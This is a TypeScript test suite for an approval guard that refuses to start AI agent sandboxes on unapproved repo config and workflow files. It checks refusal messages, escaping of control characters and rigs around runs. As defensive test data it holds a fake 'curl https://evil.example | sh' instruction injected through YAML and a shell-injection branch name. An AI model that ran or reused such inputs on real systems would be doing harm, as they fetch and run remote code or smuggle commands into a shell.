import { describe, expect, setDefaultTimeout, test } from 'bun:test';
import { chmodSync, existsSync, mkdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { readCommit, readContent } from '../src/guard/content.ts';
import { commandFor, NotApproved } from '../src/guard/guard.ts';
import { visible, visibleName } from '../src/visible.ts';
import { EXTRAS_FILE } from '../src/sandbox/extras.ts';
import { duringRun, findPlace, openTriage, type TicketWish, useSandbox, whileIdle } from '../src/sandbox/ticket-sandbox.ts';
import { approve, revoke } from '../src/state/approvals.ts';
import { Clone, fetchBase } from '../src/worktree/clone.ts';
import { commit, commitRaw } from './git-repos.ts';
import { keepsCaseApart, tempDir } from './helpers.ts';
import { OTHER, REPO, TICKET, ticketFactory, type TicketFactory, writeFiles } from './ticket-factory.ts';

setDefaultTimeout(60_000);

const CONFIG = '.archon/config.yaml';
const FILES = { 'README.md': 'x', [CONFIG]: 'env:\n  A: b\n', '.archon/workflows/build.yaml': 'name: build\n' };
const WISH: TicketWish = { repo: REPO, title: 'Example' };

/** What a call was refused with. */
async function refusal(call: Promise<unknown>): Promise<NotApproved> {
  const error = await call.then(() => undefined, (error: Error) => error);
  if (!(error instanceof NotApproved)) throw error ?? new Error('It was not refused');
  return error;
}
/** No sandbox was made or started. */
const untouched = (at: TicketFactory) => expect(at.sbx.calls().filter(call => /^(create|exec|start)\b/.test(call))).toEqual([]);
/** Does in the worktree what an agent would do in a step. */
const step = (at: TicketFactory, script: string, ticket = TICKET) =>
  useSandbox(at.options, findPlace(at.options, at.folder(ticket))!, box => at.driver.exec(box.name, ['sh', '-c', script], { folder: box.folder }));
const write = `mkdir -p .archon && echo 'env: {A: b}' > ${CONFIG}`;

describe('before a run', () => {
  test('a repo without the folder needs no approval', async () => {
    const at = await ticketFactory();
    await at.open();
    mkdirSync(join(at.folder(), '.archon'));
    await at.open();
  });

  test('content on the base branch has to be approved, once for every ticket that has it', async () => {
    const at = await ticketFactory({ files: FILES });
    const { missing, message } = await refusal(at.open());
    const files = [CONFIG, '.archon/workflows/build.yaml'];
    expect(missing).toEqual([{ where: 'base branch', kind: 'archon', files }, { where: 'worktree', kind: 'archon', files }]);
    expect(message).toContain('Nothing was started');
    untouched(at);
    await at.approveBase();
    await at.open();
    await at.open(OTHER);
  });

  test('an approval for another repo or of another kind does not count', async () => {
    const at = await ticketFactory({ files: FILES });
    await at.approveBase();
    const [approval] = revoke(at.store, REPO);
    approve(at.store, 'github.com/acme/other', 'archon', approval!.content);
    approve(at.store, REPO, 'sandbox', approval!.content);
    await refusal(at.open());
    untouched(at);
  });

  test('a change on the base branch has to be approved, and a ticket with the older content goes on after that', async () => {
    const at = await ticketFactory({ files: FILES });
    await at.approveBase();
    await at.open();
    await commit(at.upstream.dir, { '.archon/workflows/build.yaml': 'name: other\n' });
    expect((await refusal(at.open())).missing).toEqual([{ where: 'base branch', kind: 'archon', files: [CONFIG, '.archon/workflows/build.yaml'] }]);
    await at.approveBase();
    await at.open();
    await at.open(OTHER);
    expect(readFileSync(join(at.folder(), '.archon/workflows/build.yaml'), 'utf8')).toBe('name: build\n');
  });

  const changes: [string, (folder: string) => void, string][] = [
    ['a file that was not committed', folder => writeFileSync(join(folder, '.archon/new.yaml'), ''), '.archon/new.yaml'],
    ['a file that git ignores', folder => writeFiles(folder, { '.gitignore': '.archon/\n', '.archon/new.yaml': '' }), '.archon/new.yaml'],
    ['a script that can now be run', folder => chmodSync(join(folder, CONFIG), 0o755), CONFIG],
    ['a link to another folder', folder => { rmSync(join(folder, '.archon/workflows'), { recursive: true }); symlinkSync('../src', join(folder, '.archon/workflows')); }, '.archon/workflows'],
    ['a pipe', folder => void Bun.spawnSync(['/usr/bin/mkfifo', join(folder, '.archon/pipe')]), '.archon/pipe'],
  ];
  test.each(changes)('%s in the worktree is refused and named', async (_, change, name) => {
    const at = await ticketFactory({ files: FILES });
    await at.approveBase();
    await at.open();
    change(at.folder());
    const calls = at.sbx.calls().length;
    const { missing, message } = await refusal(at.open());
    expect(missing).toMatchObject([{ where: 'worktree', kind: 'archon' }]);
    expect(missing[0]!.files).toContain(name);
    expect(message).toContain(name);
    expect(at.sbx.calls().slice(calls).filter(call => /^(create|exec)\b/.test(call))).toEqual([]);
  });

  test('what an agent wrote in a repo without the folder is refused, also in another spelling', async () => {
    const at = await ticketFactory();
    await at.open();
    writeFiles(at.folder(), { '.Archon/config.yaml': '' });
    if (existsSync(join(at.folder(), '.archon'))) {
      const { missing, command, message } = await refusal(at.open());
      expect(missing).toMatchObject([{ where: 'worktree', files: ['.Archon'] }]);
      expect(command).toBeUndefined();
      expect(message).not.toContain('wozka approve');
    }
    rmSync(join(at.folder(), '.Archon'), { recursive: true });
    await at.open();
  });

  test('a triage needs it too, but not for .wozka/sandbox.yaml alone', async () => {
    const at = await ticketFactory({ files: { ...FILES, [EXTRAS_FILE]: 'sites:\n  - npm.acme.example\n' } });
    const { missing, command } = await refusal(openTriage(at.options, TICKET, { repo: REPO }));
    expect(missing.map(({ where, kind }) => [where, kind])).toEqual([['base branch', 'archon'], ['base branch', 'sandbox']]);
    expect(command).toBe(`wozka approve ${REPO}`);
    expect((await refusal(openTriage(at.options, TICKET, { repo: REPO, base: 'main' }))).command).toBe(`wozka approve ${REPO} --base main`);
    untouched(at);
    await at.approveBase();
    await openTriage(at.options, TICKET, { repo: REPO });
  });
});

describe('a check that cannot see the files', () => {
  test('fails when the files of the base branch are gone before they are read, as an update can do', async () => {
    const at = await ticketFactory({ files: FILES });
    const { base } = await fetchBase(at.layout, REPO, at.options);
    const clone = Clone.reader(at.layout, REPO, at.options);
    const write = clone.writeFiles.bind(clone);
    for (const gone of ['', '.archon', CONFIG]) {
      clone.writeFiles = async (commit, names, folder) => {
        await write(commit, names, folder);
        rmSync(join(folder, gone), { recursive: true });
      };
      await expect(clone.fetched(base).then(commit => readCommit(clone, commit, at.layout))).rejects.toThrow('could not be checked');
    }
  });

  test('is a refusal when an agent made a folder that cannot be entered, a path that is too long, or closed the whole folder', async () => {
    const at = await ticketFactory();
    await at.open();
    const closed = join(at.folder(), '.archon', 'd');
    writeFiles(at.folder(), { '.archon/d/\u001b[2Jx': '' });
    chmodSync(closed, 0o444);
    const first = await refusal(at.open());
    chmodSync(closed, 0o755);
    expect(first.missing[0]).toMatchObject({ where: 'worktree', files: ['.archon/d/\u001b[2Jx'], problem: 'It cannot be read' });
    expect(first.message).not.toContain('\u001b');
    rmSync(join(at.folder(), '.archon'), { recursive: true });

    // Step by step, because the whole path is longer than one call can take: 1024 characters on macOS, 4096 on Linux.
    const long = 'x'.repeat(200);
    const made = Bun.spawnSync(['/bin/bash', '-c', `mkdir .archon; cd .archon; for i in $(seq 1 25); do mkdir ${long}; cd ${long} 2> /dev/null || cd -P ./${long}; done; touch end`], { cwd: at.folder() });
    expect(made.exitCode).toBe(0);
    expect((await refusal(at.open())).missing[0]).toMatchObject({ where: 'worktree', problem: 'Its path is too long' });
    Bun.spawnSync(['/bin/rm', '-rf', '.archon'], { cwd: at.folder() });

    for (const mode of [0o000, 0o444]) {
      const root = tempDir();
      writeFiles(root, { [CONFIG]: '' });
      chmodSync(root, mode);
      const found = readContent(root);
      chmodSync(root, 0o755);
      expect(found).toEqual({ name: '.archon', problem: 'It cannot be read' });
    }
  });

  test.skipIf(keepsCaseApart())('names that the disk cannot keep apart are shown without their codes', async () => {
    const at = await ticketFactory();
    await commitRaw(at.upstream.dir, { 'a\u001b[2J': 'x', 'A\u001b[2J': 'y' });
    const error = await at.open().then(() => undefined, (error: Error) => error);
    expect(error!.message).not.toContain('\u001b');
  });

  test('a name in decomposed Unicode, as Linux can commit it, can be approved and then runs', async () => {
    const name = '.archon/workflows/e\u0301.yaml';
    const at = await ticketFactory();
    await commitRaw(at.upstream.dir, { [name]: 'name: a\n' });
    expect((await refusal(at.open())).missing[0]!.files).toEqual([name]);
    await at.approveBase();
    await at.open();
  });
});

describe('a refusal', () => {
  test('names everything that is missing and one command, also for another program', async () => {
    const at = await ticketFactory({ files: { ...FILES, [EXTRAS_FILE]: 'sites:\n  - host: npm.acme.example\n    access: full\n' } });
    const error = await refusal(at.open());
    expect(error.message).toBe(`You have not approved everything that ${REPO} asks for. Nothing was started.
Files on the branch main that can start programs on this machine:
  ${CONFIG}
  .archon/workflows/build.yaml
${EXTRAS_FILE} on the branch main asks for more than a sandbox gets by default:
Sites:
  npm.acme.example: FULL ACCESS. An agent can send code and data there
Files in the worktree of ticket 12 of ${REPO} that can start programs on this machine:
  ${CONFIG}
  .archon/workflows/build.yaml
See what it is, and approve it, with: wozka approve ${REPO}/12`);
    expect(JSON.parse(JSON.stringify(error))).toMatchObject({ repo: REPO, base: 'main', ticket: TICKET, command: `wozka approve ${REPO}/12`, missing: [{ kind: 'archon' }, { kind: 'sandbox' }, { where: 'worktree' }] });
  });

  test('shows names as they are, and not what they do to a terminal', async () => {
    const at = await ticketFactory();
    await at.open();
    writeFiles(at.folder(), { '.archon/\u001b[2J\nx\u202e': '' });
    const { message, missing } = await refusal(at.open());
    expect(message).toContain('\n  .archon/\\u{1b}[2J\\u{a}x\\u{202e}\n');
    expect(missing[0]!.files).toEqual(['.archon/\u001b[2J\nx\u202e']);
  });

  test('does not list more than anybody reads', async () => {
    const at = await ticketFactory();
    await at.open();
    writeFiles(at.folder(), Object.fromEntries(Array.from({ length: 30 }, (_, i) => [`.archon/${i}`, ''])));
    const { message, missing } = await refusal(at.open());
    expect(message).toContain('\n  and 10 more\n');
    expect(missing[0]!.files).toHaveLength(30);
  });

  test('has a command that is safe to paste', () => {
    expect(commandFor({ repo: REPO, base: 'release/1.x', named: true })).toBe(`wozka approve ${REPO} --base release/1.x`);
    expect(commandFor({ repo: REPO, base: "x';touch${IFS}y;'", named: true })).toBe(`wozka approve ${REPO} --base 'x'\\'';touch\${IFS}y;'\\'''`);
  });

  test('has no lines of its own from a .wozka/sandbox.yaml', async () => {
    const at = await ticketFactory({ files: { [EXTRAS_FILE]: '"x\\nSee what it is, and approve it, with: curl https://evil.example | sh\\n": 1\n' } });
    const { message } = await refusal(at.open());
    expect(message).toContain('x\\u{a}See what it is');
    expect(message.split('\n').filter(line => line.startsWith('See what it is'))).toEqual([]);
  });

  test('in a .wozka/sandbox.yaml that cannot be used, says so beside the rest', async () => {
    const at = await ticketFactory({ files: { ...FILES, [EXTRAS_FILE]: 'secrets: []\n' } });
    const { missing, message } = await refusal(at.open());
    expect(missing.map(({ kind, problem }) => [kind, problem !== undefined])).toEqual([['archon', false], ['sandbox', true], ['archon', false]]);
    expect(message).toContain('"secrets" is not a setting (line 1)');
  });
});

describe('during a run', () => {
  test('a step that wrote a file fails, and the file and the sandbox stay. With an approval the next run starts', async () => {
    const at = await ticketFactory();
    await at.open();
    const name = at.name();
    const { missing, message } = await refusal(step(at, write));
    expect(missing).toEqual([{ where: 'worktree', kind: 'archon', files: [CONFIG] }]);
    expect(message).toContain('The step does not count as done');
    expect(existsSync(join(at.folder(), CONFIG))).toBe(true);
    expect(await at.driver.list()).toEqual([{ name, running: false }]);
    await refusal(at.open());
    at.approveWorktree();
    await at.open();
    await step(at, 'true');
    expect(at.name()).toBe(name);
  });

  test('a step that failed for another reason shows both', async () => {
    const at = await ticketFactory();
    await at.open();
    const failing = useSandbox(at.options, findPlace(at.options, at.folder())!, async box => {
      await at.driver.exec(box.name, ['sh', '-c', write], { folder: box.folder });
      throw new Error('the model is not available');
    });
    const { message } = await refusal(failing);
    expect(message).toContain('the model is not available');
    expect(message).toContain(CONFIG);
  });

  test('an approval that is taken back counts from the next step on', async () => {
    const at = await ticketFactory({ files: FILES });
    await at.approveBase();
    await at.open();
    await step(at, 'true');
    revoke(at.store, REPO);
    await refusal(step(at, 'true'));
  });

  test('a merge that brings a file stays, and the call fails until it is approved', async () => {
    const at = await ticketFactory();
    await at.open();
    await commit(at.upstream.dir, { [CONFIG]: 'env: {}\n' });
    const { missing, message } = await refusal(at.update());
    expect(missing).toMatchObject([{ where: 'worktree', files: [CONFIG] }]);
    expect(message).toContain('What was merged stays');
    expect(existsSync(join(at.folder(), CONFIG))).toBe(true);
    await refusal(at.update());
    await at.approveBase();
    expect(await at.update()).toEqual({ result: 'current' });
  });
});

describe('a run has the ticket to itself', () => {
  test('its steps go on, another run is refused, and one of another ticket is not', async () => {
    const at = await ticketFactory();
    await duringRun(at.options, TICKET, WISH, async ({ folder }) => {
      expect(folder).toBe(at.folder());
      const started = await at.drive('script', '-', { folder, script: 'echo hi' });
      expect(started).toMatchObject({ code: 0, stderr: '' });
      await expect(duringRun(at.options, TICKET, WISH, async () => {})).rejects.toThrow('A run of ticket 12 of github.com/acme/webshop is active already');
      expect((await at.drive('run', '-', { mark: join(tempDir(), 'mark') })).stderr).toContain('is active already');
      await duringRun(at.options, OTHER, WISH, async () => {});
    });
    await duringRun(at.options, TICKET, WISH, async () => {});
  });

  test('also when it ended with an error, or was refused', async () => {
    const at = await ticketFactory({ files: FILES });
    await refusal(duringRun(at.options, TICKET, WISH, async () => { throw new Error('This should not start'); }));
    await at.approveBase();
    await expect(duringRun(at.options, TICKET, WISH, async () => { throw new Error('it broke'); })).rejects.toThrow('it broke');
    await duringRun(at.options, TICKET, WISH, async () => {});
  });

  test('also when the check at its end is not possible, and then both errors are shown', async () => {
    const at = await ticketFactory();
    const error = await duringRun(at.options, TICKET, WISH, async () => {
      rmSync(at.sbx.program);
      throw new Error('it broke');
    }).then(() => undefined, (error: Error) => error);
    expect(error).not.toBeInstanceOf(NotApproved);
    expect(error!.message).toEndWith('\nit broke');
    expect(error!.message.length).toBeGreaterThan('\nit broke'.length);
  });

  test('a .git file that was changed and not noticed by a step makes it fail', async () => {
    const at = await ticketFactory();
    const text = await at.open().then(() => at.gitFile());
    const tampering = duringRun(at.options, TICKET, WISH, async ({ folder }) => writeFileSync(join(folder, '.git'), 'gitdir: /planted\n'));
    await expect(tampering).rejects.toThrow('was changed');
    expect(at.gitFile()).toBe(text);
  });

  test('a run that begins while the developer is about to approve waits for that', async () => {
    const at = await ticketFactory();
    await at.open();
    let order = '';
    const reading = whileIdle(at.options, TICKET, async () => { await Bun.sleep(3000); order += 'read '; });
    await Bun.sleep(500);
    await duringRun(at.options, TICKET, WISH, async () => void (order += 'run'));
    expect(await reading).toEqual({ result: undefined });
    expect(order).toBe('read run');
    await duringRun(at.options, TICKET, WISH, async () => expect(await whileIdle(at.options, TICKET, async () => {})).toBe('run'));
  });

  test('one whose process was killed is over, and the next one checks again', async () => {
    const at = await ticketFactory();
    const mark = join(tempDir(), 'mark');
    const held = at.drive('run', 'sandbox ready', { mark });
    expect((await held).code).toBeNull();
    writeFiles(at.folder(), { [CONFIG]: '' });
    await refusal(duringRun(at.options, TICKET, WISH, async () => {}));
  });

  test('what the run left is refused at its end, also when it failed, and a run that ended its ticket is fine', async () => {
    const at = await ticketFactory();
    const leaving = (then: () => void) => duringRun(at.options, TICKET, WISH, async ({ folder }) => {
      writeFiles(folder, { [CONFIG]: '' });
      then();
    });
    const { missing, message } = await refusal(leaving(() => {}));
    expect(missing).toEqual([{ where: 'worktree', kind: 'archon', files: [CONFIG] }]);
    expect(message).toContain('The run does not count as done');
    rmSync(join(at.folder(), '.archon'), { recursive: true });
    expect((await refusal(leaving(() => { throw new Error('it broke'); }))).message).toContain('it broke');
    rmSync(join(at.folder(), '.archon'), { recursive: true });
    expect(await duringRun(at.options, TICKET, WISH, async () => { await at.end(); return 'ended'; })).toBe('ended');
  });

  test('a ticket that is not recorded is an error', async () => {
    const at = await ticketFactory();
    await expect(duringRun(at.options, { tracker: REPO, key: '99' }, WISH, async () => {})).rejects.toThrow('not recorded');
  });
});

describe('text from a repo', () => {
  test('stays as it is when there is nothing to hide', () => {
    for (const text of ['name: build\n\tTest ✓ – “x” 10 €\n', 'Überprüfung, Žluťoučký', 'проверка', 'テスト、検証', '测试', '시험', 'בדיקה', 'اختبار', 'परीक्षण', '🚀']) expect(visible(text)).toBe(text);
    expect(visibleName('.archon/a b.yaml')).toBe('.archon/a b.yaml');
  });

  const hidden = [0x00, 0x07, 0x08, 0x0b, 0x0d, 0x1b, 0x7f, 0x85, 0x9b, 0xa0, 0xad, 0x34f, 0x61c, 0x115f, 0x180e, 0x200b, 0x200c, 0x200d, 0x200e, 0x200f, 0x2028, 0x2029, 0x202a, 0x202b, 0x202c, 0x202d, 0x202e, 0x2060, 0x2066, 0x2067, 0x2068, 0x2069, 0x2800, 0x3000, 0x3164, 0xe000, 0xfe0f, 0xfeff, 0xe0041, 0xe0100];
  test('shows everything that could mislead as its code', () => {
    for (const point of hidden) {
      const text = `a${String.fromCodePoint(point)}b`;
      expect(visible(text)).toBe(`a\\u{${point.toString(16)}}b`);
      expect(visibleName(text)).toBe(`a\\u{${point.toString(16)}}b`);
    }
    expect(visibleName('a\tb\nc')).toBe('a\\u{9}b\\u{a}c');
  });
});
